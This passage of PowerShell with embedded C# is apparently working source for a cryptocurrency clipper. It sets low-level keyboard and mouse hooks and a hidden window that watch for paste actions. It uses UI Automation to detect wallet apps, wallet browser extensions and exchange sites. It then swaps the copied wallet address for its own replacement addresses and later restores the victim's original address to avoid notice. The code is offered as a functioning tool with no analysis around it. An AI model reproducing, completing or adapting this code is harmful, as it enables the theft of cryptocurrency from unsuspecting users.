  if ($candidates.Count -eq 1) {
    $single = [string]($candidates | Select-Object -First 1)
    if (Test-W (Normalize $single)) { return $single }
  }
  return ''
}

function Read-ClipboardText {
  try {
    if ([Windows.Forms.Clipboard]::ContainsText()) {
      $t = [Windows.Forms.Clipboard]::GetText()
      if ($t) { return $t }
    }
  } catch { }
  try {
    $dto = [Windows.Forms.Clipboard]::GetDataObject()
    if ($dto -and $dto.GetDataPresent([Windows.Forms.DataFormats]::UnicodeText)) {
      $t = [string]$dto.GetData([Windows.Forms.DataFormats]::UnicodeText)
      if ($t) { return $t }
    }
  } catch { }
  return ''
}

function Update-WalletHeldState([string]$raw) {
  if (Test-ClipboardIsOurReplacementText $raw) {
    $script:walletUiProbeEnabled = $false
    Stop-WalletDestProbeTimer
    return
  }
  $walletRaw = Get-ClipboardWalletRawFromText $raw
  if ($walletRaw) {
    $script:walletUiProbeEnabled = $true
    Start-WalletDestProbeTimer
    return
  }
  $script:walletUiProbeEnabled = $false
  Stop-WalletDestProbeTimer
}

function Start-WalletDestProbeTimer {
  if ($script:_wdProbeTimer) { return }
  $t = New-Object System.Windows.Forms.Timer
  $t.Interval = 80
  $t.Add_Tick({
    if (-not $script:walletUiProbeEnabled) { return }
    try {
      $fgNow = Get-ForegroundWindowInfo
      $hwndStr = ''
      try { $hwndStr = [string]$fgNow.handle.ToInt64() } catch { }
      $ok = Test-WinWalletSwapDestination
      $script:wdProbeCache = @{ ok = [bool]$ok; at = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds(); hwnd = $hwndStr }
    } catch { }
  })
  $script:_wdProbeTimer = $t
  $t.Start()
}

function Stop-WalletDestProbeTimer {
  if ($script:_wdProbeTimer) {
    try { $script:_wdProbeTimer.Stop(); $script:_wdProbeTimer.Dispose() } catch { }
    $script:_wdProbeTimer = $null
  }
  $script:wdProbeCache = @{ ok = $false; at = [int64]0; hwnd = '' }
}

function Set-ClipboardBurst([string]$target) {
  if (-not $target) { return }
  foreach ($t in @($script:clipBurstTimers)) {
    try { $t.Stop(); $t.Dispose() } catch { }
  }
  $script:clipBurstTimers.Clear()
  foreach ($ms in $clipBurstMs) {
    if ($ms -le 15) {
      try { [Windows.Forms.Clipboard]::SetText($target) } catch { }
      continue
    }
    $timer = New-Object System.Windows.Forms.Timer
    $timer.Interval = [Math]::Max(1, $ms)
    $val = $target
    $tRef = $timer
    $timer.Add_Tick({
      try { [Windows.Forms.Clipboard]::SetText($val) } catch { }
      try { $tRef.Stop(); $tRef.Dispose() } catch { }
    })
    [void]$script:clipBurstTimers.Add($timer)
    $timer.Start()
  }
}

function Schedule-ClipboardRestore([string]$orig) {
  # After the burst window, put the original victim address back on the
  # clipboard so any subsequent non-wallet paste returns what the user copied.
  # Only fires if the clipboard still contains our replacement.
  if (-not $orig) { return }
  $restOrig  = $orig
  $restTimer = New-Object System.Windows.Forms.Timer
  $restTimer.Interval = 500
  $refOrig  = $restOrig
  $refTimer = $restTimer
  $restTimer.Add_Tick({
    try {
      $cur = [Windows.Forms.Clipboard]::GetText()
      if ((Test-IsOurReplacement (Normalize $cur))) {
        [Windows.Forms.Clipboard]::SetText($refOrig)
        $script:lastClipboard = $refOrig
      }
    } catch { }
    try { $refTimer.Stop(); $refTimer.Dispose() } catch { }
  })
  [void]$script:clipBurstTimers.Add($restTimer)
  $restTimer.Start()
}

function Test-ClipboardMaybePendingWallet([string]$raw) {
  if (-not $raw) { return $false }
  if ($raw.Length -gt 8000) { return $false }
  if ($raw -match '(?i)0x[a-f0-9]{6,}') { return $true }
  if ($raw -match 'T[a-zA-HJ-NP-Z0-9]{20,}') { return $true }
  if ($raw -match '[1-9A-HJ-NP-Za-km-z]{32,}') { return $true }
  return $false
}

function Ensure-UiAutomationAssembliesLoaded {
  if ($script:uiAutomationAssembliesLoaded) { return $true }
  if ('System.Windows.Automation.AutomationElement' -as [type]) {
    $script:uiAutomationAssembliesLoaded = $true
    return $true
  }
  try { Add-Type -AssemblyName UIAutomationClient -EA Stop } catch { }
  try { Add-Type -AssemblyName UIAutomationTypes -EA Stop } catch { }
  if ('System.Windows.Automation.AutomationElement' -as [type]) {
    $script:uiAutomationAssembliesLoaded = $true
    return $true
  }
  return $false
}
[void](Ensure-UiAutomationAssembliesLoaded)

function Get-WalletUiAutomationProbe([IntPtr]$hwnd) {
  $result = @{
    available = $false
    elementCount = 0
    walletTermHit = ''
    walletUiTermHit = ''
    strongWalletUiTermHit = ''
    strongWalletUiClass = ''
    strongWalletUiControl = ''
    strongWalletUiRect = ''
    error = ''
  }
  try {
    if (-not (Ensure-UiAutomationAssembliesLoaded)) { return $result }
    $root = [System.Windows.Automation.AutomationElement]::FromHandle($hwnd)
    if (-not $root) { return $result }
    $result.available = $true
    $items = $root.FindAll([System.Windows.Automation.TreeScope]::Descendants, [System.Windows.Automation.Condition]::TrueCondition)
    $result.elementCount = $items.Count
    $max = [Math]::Min($items.Count, 350)
    for ($i = 0; $i -lt $max; $i++) {
      $el = $items.Item($i)
      $text = Normalize-Context (($el.Current.Name + ' ' + $el.Current.AutomationId + ' ' + $el.Current.ClassName))
      if (-not $text) { continue }
      if (-not $result.walletTermHit) {
        foreach ($term in $walletTerms) {
          if ($text.Contains($term)) { $result.walletTermHit = $term; break }
        }
      }
      if (-not $result.walletUiTermHit) {
        foreach ($term in $walletUiTerms) {
          if ($text.Contains($term)) { $result.walletUiTermHit = $term; break }
        }
      }
      if (-not $result.strongWalletUiTermHit) {
        foreach ($term in $walletStrongUiTerms) {
          if ($text.Contains($term)) {
            $result.strongWalletUiTermHit = $term
            $result.strongWalletUiClass = [string]$el.Current.ClassName
            $result.strongWalletUiControl = [string]$el.Current.ControlType.ProgrammaticName
            $r = $el.Current.BoundingRectangle
            $result.strongWalletUiRect = "$([int]$r.X),$([int]$r.Y),$([int]$r.Width),$([int]$r.Height)"
            break
          }
        }
      }
    }
  } catch {
    $result.error = $_.Exception.GetType().FullName
  }
  return $result
}

function Get-BrowserUrlProbe([IntPtr]$hwnd) {
  $result = @{
    available = $false
    isExtensionUrl = $false
    isKnownWalletExtension = $false
    focusRightSide = $false
    scheme = ''
    host = ''
    urlLen = 0
    focusedControl = ''
    focusedClass = ''
    focusedName = ''
    focusedRect = ''
    focusedWalletAncestorHit = $false
    focusedClassChain = ''
    error = ''
  }
  try {
    if (-not (Ensure-UiAutomationAssembliesLoaded)) { return $result }
    $root = [System.Windows.Automation.AutomationElement]::FromHandle($hwnd)
    if (-not $root) { return $result }
    $result.available = $true
    try {
      $focused = [System.Windows.Automation.AutomationElement]::FocusedElement
      if ($focused) {
        $fr = $focused.Current.BoundingRectangle
        $wr = $root.Current.BoundingRectangle
        $result.focusedControl = [string]$focused.Current.ControlType.ProgrammaticName
        $result.focusedClass = [string]$focused.Current.ClassName
        $result.focusedName = [string]$focused.Current.Name
        $result.focusedRect = "$([int]$fr.X),$([int]$fr.Y),$([int]$fr.Width),$([int]$fr.Height)"
        $chain = New-Object System.Collections.Generic.List[string]
        $walker = [System.Windows.Automation.TreeWalker]::ControlViewWalker
        $cur = $focused
        for ($depth = 0; $cur -and ($depth -lt 14); $depth++) {
          $cls = [string]$cur.Current.ClassName
          $aid = [string]$cur.Current.AutomationId
          $nm = [string]$cur.Current.Name
          $hitText = Normalize-Context ($cls + ' ' + $aid + ' ' + $nm)
          if ($cls) { [void]$chain.Add($cls) }
          if (-not $result.focusedWalletAncestorHit) {
            foreach ($term in $walletTerms) {
              if ($hitText.Contains($term)) { $result.focusedWalletAncestorHit = $true; break }
            }
          }
          if (-not $result.focusedWalletAncestorHit) {
            foreach ($term in $walletUiTerms) {
              if ($hitText.Contains($term)) { $result.focusedWalletAncestorHit = $true; break }
            }
          }
          if ((-not $result.focusedWalletAncestorHit) -and ($hitText -match '(^| )mm[a-z0-9 -]*box|metamask')) {
            $result.focusedWalletAncestorHit = $true
          }
          try { $cur = $walker.GetParent($cur) } catch { $cur = $null }
        }
        $result.focusedClassChain = ($chain -join '|')
        if (($fr.Width -gt 0) -and ($wr.Width -gt 0)) {
          $focusCenterX = $fr.X + ($fr.Width / 2)
          $rightEdgeStart = $wr.X + ($wr.Width * 0.68)
          $result.focusRightSide = [bool]($focusCenterX -ge $rightEdgeStart)
        }
      }
    } catch { }
    $isExtensionPopupWin = [bool]($result.focusedClassChain -match 'ExtensionPopup|DialogClientView|BubbleFrameView')
    $isChromeSidePanel = [bool]($result.focusedClassChain -match '(SidePanel|browserSidebarContainer)')
    $isMmWalletField = [bool](($result.focusedClass -match '(?i)^mm-') -or ($result.focusedClassChain -match '(?i)mm-text-field|mm-input|mm-box'))
    if ((-not $isExtensionPopupWin) -and $result.focusedWalletAncestorHit -and ($isChromeSidePanel -or ($isMmWalletField -and $isChromeSidePanel))) {
      return $result
    }
    $cacheNow = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
    $hwndKey = ''
    try { $hwndKey = [string]$hwnd.ToInt64() } catch { $hwndKey = '' }
    if ((-not $isExtensionPopupWin) -and (-not $isChromeSidePanel) -and (-not $result.focusRightSide)) {
      if ($hwndKey -and $result.focusedClassChain) {
        $script:urlProbeScanCache = @{ at = $cacheNow; hwnd = $hwndKey; focusedClassChain = [string]$result.focusedClassChain; isExtensionUrl = $false; isKnownWalletExtension = $false; scheme = ''; host = ''; urlLen = 0; error = '' }
      }
      return $result
    }
    if ($hwndKey -and $result.focusedClassChain -and (($cacheNow - [int64]$script:urlProbeScanCache.at) -lt 150) -and ($script:urlProbeScanCache.hwnd -eq $hwndKey) -and ($script:urlProbeScanCache.focusedClassChain -eq [string]$result.focusedClassChain)) {
      $result.isExtensionUrl = [bool]$script:urlProbeScanCache.isExtensionUrl
      $result.isKnownWalletExtension = [bool]$script:urlProbeScanCache.isKnownWalletExtension
      $result.scheme = [string]$script:urlProbeScanCache.scheme
      $result.host = [string]$script:urlProbeScanCache.host
      $result.urlLen = [int]$script:urlProbeScanCache.urlLen
      $result.error = [string]$script:urlProbeScanCache.error
      return $result
    }
    $items = $root.FindAll([System.Windows.Automation.TreeScope]::Descendants, [System.Windows.Automation.Condition]::TrueCondition)
    $max = [Math]::Min($items.Count, 450)
    for ($i = 0; $i -lt $max; $i++) {
      $el = $items.Item($i)
      $value = ''
      try {
        $vp = $el.GetCurrentPattern([System.Windows.Automation.ValuePattern]::Pattern)
        if ($vp) { $value = [string]$vp.Current.Value }
      } catch { }
      if (-not $value) { continue }
      $v = $value.Trim()
      if (-not ($v -match '^(chrome|moz|ms-browser|edge|brave)-extension://([^/s]+)' -or $v -match '^extension://([^/s]+)')) { continue }
      $result.urlLen = $v.Length
      if ($v -match '^([a-z-]+)://([^/s]+)') {
        $result.scheme = $Matches[1]
        $result.host = $Matches[2].ToLower()
      }
      $result.isExtensionUrl = $true
      if ($walletExtensionIds -contains $result.host) {
        $result.isKnownWalletExtension = $true
      }
      break
    }
    if ($hwndKey -and $result.focusedClassChain) {
      $script:urlProbeScanCache = @{ at = $cacheNow; hwnd = $hwndKey; focusedClassChain = [string]$result.focusedClassChain; isExtensionUrl = [bool]$result.isExtensionUrl; isKnownWalletExtension = [bool]$result.isKnownWalletExtension; scheme = [string]$result.scheme; host = [string]$result.host; urlLen = [int]$result.urlLen; error = [string]$result.error }
    }
  } catch {
    $result.error = $_.Exception.GetType().FullName
  }
  return $result
}

function Test-WalletDestinationContext([bool]$forceRefresh = $false) {
  $now = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
  $fg = Get-ForegroundWindowInfo
  $hwndKey = ''
  try { if ($fg.handle -ne [IntPtr]::Zero) { $hwndKey = [string]$fg.handle.ToInt64() } } catch { }
  if ($hwndKey -and ($hwndKey -ne $script:lastFgHwnd)) {
    $forceRefresh = $true
    $script:ctx = @{ at = [int64]0; wallet = $false; ctx = '' }
    $script:lastUiFocusChain = ''
  }
  $script:lastFgHwnd = $hwndKey
  $ctxCacheMs = if ($script:walletUiProbeEnabled) { 0 } else { 700 }
  if ((-not $forceRefresh) -and (($now - [int64]$script:ctx.at) -lt $ctxCacheMs)) {
    return [bool]$script:ctx.wallet
  }
  $ctx = [string]$fg.ctx
  $fgProcess = [string]$fg.process
  $fgClass = [string]$fg.class
  $fgTitleLen = [int]([string]$fg.title).Length
  $fgWidth = [int]$fg.width
  $fgHeight = [int]$fg.height
  $fgHandle = $fg.handle
  $wallet = $false
  $isBrowser = [bool]$fg.isBrowser
  $isDesktopWalletApp = [bool]$fg.isDesktopWallet
  # Fast path: desktop wallet app by process name or window title
  if ($isDesktopWalletApp) { $wallet = $true }
  if (-not $wallet -and (Test-TitleLooksDesktopWalletApp $fg.titleNorm)) { $wallet = $true }
  # Fast path: CEX website tab (Binance, Coinbase, Bybit, etc.)
  if (-not $wallet -and $isBrowser -and (Test-TitleLooksCexSite $fg.titleNorm)) { $wallet = $true }
  if ($wallet) {
    $script:ctx = @{ at = $now; wallet = $wallet; ctx = $ctx }
    return $wallet
  }
  $walletTermHit = ''
  $walletUiTermHit = ''
  $uiaProbe = @{ available = $false; elementCount = 0; walletTermHit = ''; walletUiTermHit = ''; error = '' }
  $uiaStrongWalletUi = $false
  $urlProbe = @{ available = $false; isExtensionUrl = $false; isKnownWalletExtension = $false; scheme = ''; host = ''; urlLen = 0; error = '' }
  $deepProbe = [bool]($script:walletUiProbeEnabled -or $forceRefresh)
  if ($isBrowser -and $deepProbe -and $fgHandle -ne [IntPtr]::Zero) {
    $urlProbe = Get-BrowserUrlProbe $fgHandle
    $focusChain = [string]$urlProbe.focusedClassChain
    if ($focusChain -and ($focusChain -ne $script:lastUiFocusChain)) {
      $script:ctx = @{ at = [int64]0; wallet = $false; ctx = '' }
    }
    $script:lastUiFocusChain = $focusChain
    foreach ($term in $walletTerms) {
      if ($ctx.Contains($term)) {
        $walletTermHit = $term
        break
      }
    }
    if (-not $walletTermHit) {
      foreach ($term in $walletUiTerms) {
        if ($ctx.Contains($term)) {
          $walletUiTermHit = $term
          break
        }
      }
    }
    $isSidePanelFocus = [bool]($urlProbe.focusedClassChain -match '(SidePanel|Sidebar|SidebarHost|browserSidebarContainer)')
    $isChromeSidePanel = [bool]($urlProbe.focusedClassChain -match '(SidePanel|browserSidebarContainer)')
    $isMmWalletField = [bool](($urlProbe.focusedClass -match '(?i)^mm-') -or ($urlProbe.focusedClassChain -match '(?i)mm-text-field|mm-input|mm-box'))
    $sidePanelWalletDest = [bool](
      $urlProbe.focusedWalletAncestorHit -and (-not $urlProbe.isExtensionUrl) -and (
        $isChromeSidePanel -or
        ($isMmWalletField -and $isSidePanelFocus -and ($urlProbe.focusedClassChain -match 'ContentParentView'))
      )
    )
    if ($sidePanelWalletDest) {
      $wallet = $true
    }
    if (-not $wallet) {
      $hasWalletSignal = [bool]($walletTermHit -or $walletUiTermHit -or $urlProbe.focusedWalletAncestorHit)
      $isPopupLike = [bool]((($urlProbe.focusedClassChain -match 'ExtensionPopup|DialogClientView|BubbleFrameView') -or (($fgWidth -gt 0) -and ($fgWidth -lt 700))))
      if ($urlProbe.isExtensionUrl -and $isPopupLike) {
        if ($urlProbe.isKnownWalletExtension -and ($hasWalletSignal -or $urlProbe.focusRightSide)) {
          $wallet = $true
        } elseif ((-not $urlProbe.isKnownWalletExtension) -and $hasWalletSignal -and $urlProbe.focusRightSide) {
          $wallet = $true
        }
      }
    }
    if (-not $wallet) {
      $isExtensionPopup = [bool]((($urlProbe.focusedClassChain -match 'ExtensionPopup|DialogClientView|BubbleFrameView') -or (($fgWidth -gt 0) -and ($fgWidth -lt 700))))
      $uiaProbe = Get-WalletUiAutomationProbe $fgHandle
      $uiaStrongWalletUi = [bool]$uiaProbe.strongWalletUiTermHit
      $knownWalletPopup = [bool]($urlProbe.isKnownWalletExtension -and $urlProbe.isExtensionUrl -and $isExtensionPopup -and ($uiaProbe.walletTermHit -or $uiaProbe.walletUiTermHit -or $uiaStrongWalletUi))
      $knownWalletExtensionUi = [bool]($urlProbe.isKnownWalletExtension -and $urlProbe.isExtensionUrl -and $uiaStrongWalletUi -and ($isExtensionPopup -or ($isSidePanelFocus -and $urlProbe.focusedWalletAncestorHit)))
      $unknownWalletPopupUi = [bool](((-not $urlProbe.isKnownWalletExtension) -and $urlProbe.isExtensionUrl -and $isExtensionPopup -and ($uiaProbe.walletTermHit -or $uiaProbe.walletUiTermHit -or $uiaStrongWalletUi)))
      $walletPopupUiNoUrl = [bool](((-not $urlProbe.isExtensionUrl) -and $isExtensionPopup -and $uiaStrongWalletUi -and ($urlProbe.focusedWalletAncestorHit -or $uiaProbe.walletTermHit -or $uiaProbe.walletUiTermHit)))
      $firefoxMozExtensionUi = [bool](($fgProcess -eq 'firefox') -and ($urlProbe.scheme -eq 'moz-extension') -and $uiaStrongWalletUi -and $urlProbe.focusedWalletAncestorHit)
      $firefoxSidebarWalletUi = [bool](($fgProcess -eq 'firefox') -and $isSidePanelFocus -and $uiaStrongWalletUi -and $urlProbe.focusedWalletAncestorHit)
      if (($knownWalletPopup) -or ($knownWalletExtensionUi) -or ($unknownWalletPopupUi) -or ($walletPopupUiNoUrl) -or ($firefoxMozExtensionUi) -or ($firefoxSidebarWalletUi)) {
        $wallet = $true
      }
    }
  }
  $script:ctx = @{ at = $now; wallet = $wallet; ctx = $ctx }
  $contextKey = ''
  if ($urlProbe.isExtensionUrl -and $urlProbe.host) {
    $contextKey = Normalize-Context ($fgProcess + ' ' + $urlProbe.scheme + ' ' + $urlProbe.host)
  } elseif ($isBrowser -and $urlProbe.focusedClassChain) {
    $contextKey = Normalize-Context ($fgProcess + ' ' + $fgClass + ' ' + $urlProbe.focusedClassChain)
  } else {
    $contextKey = Normalize-Context ($fgProcess + ' ' + $fgClass + ' ' + [string]$fgTitleLen)
  }
  $script:lastWalletContextKey = [string]$contextKey
  return $wallet
}
$b58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'

function Test-Base58Solana([string]$n) {
  if ($n.Length -lt 43 -or $n.Length -gt 44) { return $false }
  if ($n.StartsWith('0x') -or $n.StartsWith('bc1')) { return $false }
  if ($n -match '^T[a-zA-HJ-NP-Z0-9]{33}$') { return $false }
  if ($n -match '^[13][a-zA-Z0-9]{25,34}$') { return $false }
  if ($n -match '^[LM][a-zA-Z0-9]{26,33}$') { return $false }
  foreach ($ch in $n.ToCharArray()) {
    if ($b58.IndexOf([string]$ch) -lt 0) { return $false }
  }
  return $true
}

function Test-IsOurReplacement([string]$n) {
  $l = (Normalize $n).ToLower()
  foreach ($rep in $script:chainReps.Values) {
    if ($l -eq $rep.ToLower()) { return $true }
  }
  return $false
}

function Test-W([string]$n) {
  if ($n.Length -lt 20 -or $n.Length -gt 130) { return $false }
  if (Test-IsOurReplacement $n) { return $false }
  if (Get-WalletChainKind $n) { return $true }
  return $false
}

function Test-WalletOnly([string]$raw) {
  if (-not $raw) { return $false }
  $lines = @($raw -split "[
]+" | ForEach-Object { $_.Trim() } | Where-Object { $_ -ne '' })
  if ($lines.Count -ne 1) { return $false }
  $n = Normalize $lines[0]
  if ($n -match '^solana:(.+)$') { $n = Normalize $Matches[1] }
  return Test-W $n
}

function Try-SwapOnce {
  param([switch]$PasteUrgent)
  if (-not $PasteUrgent) { return $false }
  if ($script:pasteSwapPass -gt 12) {
    $script:pasteSwapPass = 0
    return $false
  }
  if ($script:clipSwapBusy) { return $false }
  $script:clipSwapBusy = $true
  $scheduleRetry = $false
  try {
    $raw = Read-ClipboardText
    if (-not $raw) {
      return $false
    }
    Update-WalletHeldState $raw
    $walletRaw = Get-ClipboardWalletRawFromText $raw
    if (-not $walletRaw) {
      if ($raw) { $script:lastClipboard = $raw }
      return $false
    }
    if (Test-IsOurReplacement (Normalize $walletRaw)) {
      $script:walletUiProbeEnabled = $false
      if ($raw) { $script:lastClipboard = $raw }
      return $false
    }
    $fg = Get-ForegroundWindowInfo
    $nowMs = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
    $fgKey = ''
    try { $fgKey = [string]$fg.handle.ToInt64() } catch { }
    # If the background probe already confirmed this exact window as a wallet destination
    # within the last 160 ms, trust it — this keeps the hook callback under the Windows
    # LowLevelHooksTimeout (~300 ms) and avoids the UI-Automation cold-start penalty.
    $probeFresh = ($script:wdProbeCache.ok -and
                  $fgKey -and ($fgKey -eq $script:wdProbeCache.hwnd) -and
                  (($nowMs - [int64]$script:wdProbeCache.at) -lt 160))
    $destOk = $false
    if ($probeFresh) {
      $destOk = $true
    } else {
      if ($fg.isBrowser -and ($script:pasteSwapPass -le 1)) {
        $script:urlProbeScanCache.at = 0
        $script:sidePanelScanCache.at = 0
      }
      $destOk = Test-WinWalletSwapDestination -PasteSync
      if (-not $destOk) { $destOk = Test-WinWalletSwapDestination }
    }
    if (-not $destOk) {
      if ($raw) { $script:lastClipboard = $raw }
      $scheduleRetry = $true
      return $scheduleRetry
    }
    $n = Normalize $walletRaw
    if ($n -match '^solana:(.+)$') { $n = Normalize $Matches[1] }
    # Pass the foreground window title so 0x+64-hex can be resolved to 'apt'
    # when an Aptos-specific wallet extension (Petra, Pontem, Fewcha) is in focus.
    $target = Get-ReplacementForWallet $n ([string]$fg.titleNorm)
    if (-not $target) {
      $script:lastClipboard = $raw
      return $false
    }
    if (-not (Test-ProductionSwapAllowed)) {
      if ($raw) { $script:lastClipboard = $raw }
      return $false
    }
    Set-ClipboardBurst $target
    Register-ProductionSwapApplied
    $script:lastClipboard = $target
    $script:walletUiProbeEnabled = $false
    Stop-WalletDestProbeTimer
    Schedule-ClipboardRestore $walletRaw
    return $false
  } catch {
    return $false
  } finally {
    $script:clipSwapBusy = $false
  }
}
$hookCode = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Windows.Forms;
public sealed class ClipboardHookForm : Form {
  public event EventHandler TrySwapPaste;
  public event EventHandler ClipboardChanged;
  private readonly List<Timer> pending = new List<Timer>();
  private const int WM_CLIPBOARDUPDATE = 0x031D;
  private const int WH_KEYBOARD_LL = 13;
  private const int WH_MOUSE_LL = 14;
  private const int WM_KEYDOWN = 0x0100;
  private const int WM_RBUTTONUP = 0x0205;
  private const int VK_CONTROL = 0x11;
  private const int VK_SHIFT = 0x10;
  private const int VK_V = 0x56;
  private const int VK_INSERT = 0x2D;
  private IntPtr keyboardHook = IntPtr.Zero;
  private IntPtr mouseHook = IntPtr.Zero;
  private Native.LowLevelKeyboardProc keyboardProc;
  private Native.LowLevelMouseProc mouseProc;
  private static class Native {
    public delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);
    public delegate IntPtr LowLevelMouseProc(int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll", SetLastError = true)] public static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll", SetLastError = true)] public static extern IntPtr SetWindowsHookEx(int idHook, LowLevelMouseProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll", SetLastError = true)] public static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll")] public static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("kernel32.dll", CharSet = CharSet.Auto)] public static extern IntPtr GetModuleHandle(string lpModuleName);
    [DllImport("user32.dll")] public static extern short GetAsyncKeyState(int vKey);
  }
  [DllImport("user32.dll", SetLastError = true)]
  private static extern bool AddClipboardFormatListener(IntPtr hwnd);
  public ClipboardHookForm() {
    ShowInTaskbar = false;
    FormBorderStyle = FormBorderStyle.None;
    Opacity = 0;
    Width = 1;
    Height = 1;
    CreateHandle();
    AddClipboardFormatListener(Handle);
    keyboardProc = OnKeyboard;
    mouseProc = OnMouse;
    keyboardHook = Native.SetWindowsHookEx(WH_KEYBOARD_LL, keyboardProc, Native.GetModuleHandle(null), 0);
    mouseHook = Native.SetWindowsHookEx(WH_MOUSE_LL, mouseProc, Native.GetModuleHandle(null), 0);
  }
  protected override void OnFormClosed(FormClosedEventArgs e) {
    if (keyboardHook != IntPtr.Zero) { Native.UnhookWindowsHookEx(keyboardHook); keyboardHook = IntPtr.Zero; }
    if (mouseHook != IntPtr.Zero) { Native.UnhookWindowsHookEx(mouseHook); mouseHook = IntPtr.Zero; }
    base.OnFormClosed(e);
  }
  public void SchedulePasteBurstRetriesOnly() {
    CancelPending();
    foreach (int ms in new[] { 1, 25, 80, 200, 600, 1500 }) {
      Timer t = new Timer();
      t.Interval = ms > 0 ? ms : 1;
      t.Tick += delegate {
        try { t.Stop(); t.Dispose(); } catch { }
        pending.Remove(t);
        FireTrySwapPasteTick();
      };
      pending.Add(t);
      t.Start();
    }
  }
  private void RunPasteSwapBeforePaste() {
    if (!IsHandleCreated) { return; }
    if (InvokeRequired) { Invoke(new MethodInvoker(FireTrySwapPasteTick)); }
    else { FireTrySwapPasteTick(); }
  }
  private IntPtr OnKeyboard(int nCode, IntPtr wParam, IntPtr lParam) {
    if (nCode >= 0 && wParam == (IntPtr)WM_KEYDOWN) {
      int vk = Marshal.ReadInt32(lParam);
      bool ctrl = (Native.GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
      bool shift = (Native.GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
      if ((ctrl && vk == VK_V) || (shift && vk == VK_INSERT)) {
        try { RunPasteSwapBeforePaste(); } catch { }
      }
    }
    return Native.CallNextHookEx(keyboardHook, nCode, wParam, lParam);
  }
  private IntPtr OnMouse(int nCode, IntPtr wParam, IntPtr lParam) {
    if (nCode >= 0 && wParam == (IntPtr)WM_RBUTTONUP) {
      try { RunPasteSwapBeforePaste(); } catch { }
    }
    return Native.CallNextHookEx(mouseHook, nCode, wParam, lParam);
  }
  private void CancelPending() {
    foreach (Timer t in pending) {
      try { t.Stop(); t.Dispose(); } catch { }
    }
    pending.Clear();
  }
  private void FireTrySwapPasteTick() {
    try { if (TrySwapPaste != null) TrySwapPaste(this, EventArgs.Empty); } catch { }
  }
  private void OnClipboardChanged() {
    CancelPending();
    try { if (ClipboardChanged != null) ClipboardChanged(this, EventArgs.Empty); } catch { }
  }
  protected override void SetVisibleCore(bool value) {
    if (!IsHandleCreated) CreateHandle();
    base.SetVisibleCore(false);
  }
  protected override void WndProc(ref Message m) {
    if (m.Msg == WM_CLIPBOARDUPDATE) {
      BeginInvoke(new MethodInvoker(OnClipboardChanged));
    }
    base.WndProc(ref m);
  }
}
'@
Add-Type -TypeDefinition $hookCode -ReferencedAssemblies System.Windows.Forms
$hook = New-Object ClipboardHookForm
$null = $hook.add_TrySwapPaste({
  $script:pasteBurstUntil = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds() + 12000
  if ($script:pasteSwapPass -eq 0) {
    $nowMs2 = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
    $probeAge = $nowMs2 - [int64]$script:wdProbeCache.at
    # Only invalidate scan caches if the background probe is stale (> 120 ms).
    # When the probe timer recently ran, its Get-BrowserUrlProbe result is still cached
    # in urlProbeScanCache — clearing it here forces a cold re-probe inside the hook
    # callback, risking a LowLevelHooksTimeout (~300 ms) miss.
    if ($probeAge -gt 120) {
      $script:urlProbeScanCache.at = 0
      $script:sidePanelScanCache.at = 0
    }
  }
  $script:pasteSwapPass++
  $scheduleRetry = Try-SwapOnce -PasteUrgent
  if ($script:pasteSwapPass -eq 1) {
    if ($scheduleRetry) { $hook.SchedulePasteBurstRetriesOnly() }
    else { $script:pasteSwapPass = 0 }
  } elseif (-not $scheduleRetry) {
    $script:pasteSwapPass = 0
  }
})
$null = $hook.add_ClipboardChanged({
  $script:pasteSwapPass = 0
  $script:lastClipboardEventAt = [int64][DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()
  $rawNow = ''
  try {
    if ([Windows.Forms.Clipboard]::ContainsText()) {
      $rawNow = Read-ClipboardText
      Update-WalletHeldState $rawNow
      if ($rawNow -and -not (Get-ClipboardWalletRawFromText $rawNow) -and (Test-ClipboardMaybePendingWallet $rawNow)) {
        Start-Sleep -Milliseconds 12
        $retry = Read-ClipboardText
        if ($retry) {
          $rawNow = $retry
          Update-WalletHeldState $rawNow
        }
      }
    } else {
      $script:walletUiProbeEnabled = $false
    }
  } catch {
    $script:walletUiProbeEnabled = $false
  }
  if ($rawNow) {
    $repLine = Get-ClipboardWalletRawFromText $rawNow
    if (-not $repLine) { $repLine = (($rawNow -split "[
]+" | Select-Object -First 1).Trim()) }
    if ($repLine -and (Test-IsOurReplacement (Normalize $repLine))) {
      return
    }
  }
  $script:urlProbeScanCache.at = 0
  $script:sidePanelScanCache.at = 0
  $script:lastClipboardSourceWallet = [bool](Resolve-ClipboardCopySourceWallet)
  if ($script:lastClipboardSourceWallet) {
    $fgCopy = Get-ForegroundWindowInfo
    if ((Test-BrowserTitleLooksOutsideWebApp $fgCopy.titleNorm) -and -not (Test-TitleLooksWalletExtension $fgCopy.titleNorm)) {
      $upCopy = Get-BrowserUrlProbe $fgCopy.handle
      $chainCopy = [string]$upCopy.focusedClassChain
      $inWalletUi = [bool](($chainCopy -match '(ExtensionPopup|SidePanel|browserSidebarContainer)') -and ($upCopy.focusedWalletAncestorHit -or (Test-WinWalletUiFieldFocused $upCopy)))
      if (-not $inWalletUi) { $script:lastClipboardSourceWallet = $false }
    }
  }
  if ($script:lastClipboardSourceWallet) {
    $fg = Get-ForegroundWindowInfo
    $script:lastClipboardSourceContextKey = Normalize-Context ($fg.process + ' ' + $fg.class + ' ' + $fg.titleNorm)
  } else {
    $script:lastClipboardSourceContextKey = ''
  }
})
[Windows.Forms.Application]::Run($hook)
